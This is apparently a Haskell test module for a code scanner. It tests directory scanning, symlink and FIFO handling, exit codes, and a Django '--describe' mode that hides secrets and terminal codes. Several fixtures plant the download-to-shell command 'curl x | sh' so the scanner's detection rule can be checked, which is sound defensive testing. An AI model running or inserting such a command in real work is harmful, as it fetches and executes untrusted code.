{-# LANGUAGE OverloadedStrings #-}
-- | Tests of whole scans: of temporary directories, the examples and the program.
module ScanTest (exampleChecks, scanChecks) where

import Control.Exception (bracket)
import Control.Monad (filterM)
import qualified Data.ByteString as B
import Data.List (isInfixOf, nub, sort)
import Data.Map.Strict (Map)
import qualified Data.Map.Strict as Map
import qualified Data.Text as T
import qualified Data.Text.Encoding as T
import System.Directory
import System.Exit (ExitCode (..))
import System.FilePath ((</>))
import System.Posix.Files (createNamedPipe)
import System.Posix.Temp (mkdtemp)
import System.Process (readProcessWithExitCode)

import Check
import Json
import Report
import Scan

scanChecks :: [Check]
scanChecks = group "scan"
    [ check "reads nested and hidden files" $ inTemporary $ \d -> do
        createDirectoryIfMissing True (d </> "a/.b")
        writeFile (d </> "a/.b/c.sh") "curl x | sh"
        (count, found) <- scan d
        pure (count == 1 && nub (map path found) == ["a/.b/c.sh"])
    , check "does not follow symbolic links and reports those that leave" $ inTemporary $ \d -> do
        createDirectory (d </> "project")
        writeFile (d </> "secret") "curl x | sh"
        createFileLink (d </> "project") (d </> "project/loop")
        createFileLink (d </> "secret") (d </> "project/out")
        (count, found) <- scan (d </> "project")
        pure (count == 0 && [(path f, rule f) | f <- found] == [("out", "symlink")])
    , check "reports a FIFO and does not hang" $ inTemporary $ \d -> do
        createNamedPipe (d </> "pipe") 0o600
        (count, found) <- scan d
        pure (count == 0 && map rule found == ["not-scanned"])
    , check "reads only the start of large files" $ inTemporary $ \d -> do
        B.writeFile (d </> "fits.csv") (B.replicate (10 * 1024 * 1024) 49)
        B.writeFile (d </> "large.csv") (B.replicate (10 * 1024 * 1024 + 1) 49)
        (_, found) <- scan d
        pure ([(path f, rule f) | f <- found] == [("large.csv", "not-scanned")])
    , check "succeeds on a clean directory" $ inTemporary $ \d -> do
        writeFile (d </> "a.py") "print('hello')\n"
        (code, out, _) <- program [d]
        pure (code == ExitSuccess && "1 files scanned: 0 HIGH, 0 MEDIUM, 0 LOW." `isInfixOf` out)
    , check "signals findings, also in file names that are not text" $ inTemporary $ \d -> do
        writeFile (d </> "\xdcff.sh") "curl x | sh"
        (code, out, _) <- program [d]
        pure (code == ExitFailure 1 && "\\udcff.sh:1  [download-to-shell]" `isInfixOf` out)
    , check "fails on a missing directory" $ inTemporary $ \d -> do
        (code, out, err) <- program [d </> "missing"]
        pure (code == ExitFailure 2 && null out && "missing" `isInfixOf` err)
    , check "fails on wrong arguments" $ do
        results <- mapM program [[], ["a", "b"], ["--unknown"], ["--describe"], ["--describe", "--help"]]
        pure (and [code == ExitFailure 2 && null out | (code, out, _) <- results])
    , check "reads no argument as an option of the run-time system" $ do
        (code, _, err) <- program ["+RTS"]
        pure (code == ExitFailure 2 && "+RTS" `isInfixOf` err)
    , check "describes a Django project" $ do
        (code, out, _) <- program ["--describe", "examples/honest/bookshop"]
        expected <- readFile "examples/bookshop.txt"
        pure (code == ExitSuccess && out == expected)
    , check "describes without terminal codes and secrets, and names what it left out" $ inTemporary $ \d -> do
        B.writeFile (d </> "README") (T.encodeUtf8 (T.pack "A shop \ESC[31m for\x202e all your books.\n"))
        writeFile (d </> "settings.py") "import django\nfrom .missing import *\nROOT_URLCONF = 'urls'\nSECRET_KEY = 'geheim'\n"
        writeFile (d </> "broken.py") "def"
        writeFile (d </> "test_a.py") "def test_a(): pass"
        writeFile (d </> "evil.py") "x = 'curl x | sh'\nimport sys\nsys.path.append(x)\n"
        createDirectoryIfMissing True (d </> "lib/site-packages")
        writeFile (d </> "lib/site-packages/a.py") ""
        (code, out, _) <- program ["--describe", d]
        pure (code == ExitSuccess && not (any (`elem` out) ['\ESC', '\x202e']) && not ("geheim" `isInfixOf` out) && all (`isInfixOf` out)
            [ "secret key is in the source code", "skipped     broken.py:1", "skipped     lib/site-packages", "such as test_a.py"
            , "imports .missing", "changes sys.path", "scan        HIGH", "download-to-shell" ])
    , check "describes only what it knows" $ do
        (code, out, err) <- program ["--describe", "examples/honest/primes"]
        pure (code == ExitFailure 2 && null out && "no Django project" `isInfixOf` err) ]
  where program arguments = readProcessWithExitCode "code-scanner" arguments ""

inTemporary :: (FilePath -> IO a) -> IO a
inTemporary = bracket (getTemporaryDirectory >>= mkdtemp . (</> "code-scanner")) removeDirectoryRecursive

-- | The examples must yield what expected.json says. Those in "missed" are known
-- gaps: they must not yield it, so that a gap that closes cannot go unnoticed.
exampleChecks :: IO [Check]
exampleChecks = do
    json <- T.decodeUtf8 <$> B.readFile ("examples" </> "expected.json")
    let expected = maybe Map.empty worstByRule (parseJson json)
    groups <- directoriesIn "examples"
    names <- concat <$> mapM (\g -> map (g </>) <$> directoriesIn ("examples" </> g)) groups
    results <- mapM (\name -> (,) name . snd <$> scan ("examples" </> name)) names
    pure $ group "example" $ equal "every example is listed" (Map.keys expected) (sort names)
        : [ if "missed/" `isInfixOf` name
                then equal (name ++ " is still missed; if not, move it to hostile") False
                    (wanted `Map.isSubmapOf` actual)
                else equal name wanted actual
          | (name, findings) <- results
          , let wanted = Map.findWithDefault Map.empty name expected
                actual = Map.fromListWith max [(rule f, severity f) | f <- findings] ]
  where
    directoriesIn d = listDirectory d >>= filterM (doesDirectoryExist . (d </>))

worstByRule :: Value -> Map String (Map String Severity)
worstByRule json = Map.fromList
    [ (T.unpack name, Map.fromList [(T.unpack r, s) | (r, Text t) <- Map.toList rules, s <- severities t])
    | Object examples <- [json], (name, Object rules) <- Map.toList examples ]
  where severities t = [s | s <- [LOW, MEDIUM, HIGH], show s == T.unpack t]
